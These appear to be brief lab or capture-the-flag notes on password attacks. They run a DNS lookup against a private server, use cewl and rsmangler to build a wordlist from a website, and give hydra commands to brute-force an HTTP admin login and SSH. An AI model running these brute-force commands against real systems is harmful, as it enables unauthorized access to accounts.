`nslookup -vc 10.0.5.21 10.0.5.22` to find the hostname of that pesky server using the dns server (10.0.5.22)

cewl to get common words from the website

`cat [file] | rsmangler --file - > [newfile]` to get mangled file of potential passwords

hydra -l [user] -P /usr/share/wordlists/[mangled file] http-post://[IP]/admin

hydra -l [user] -P /usr/share/wordlists/[mangled file] ssh://[IP]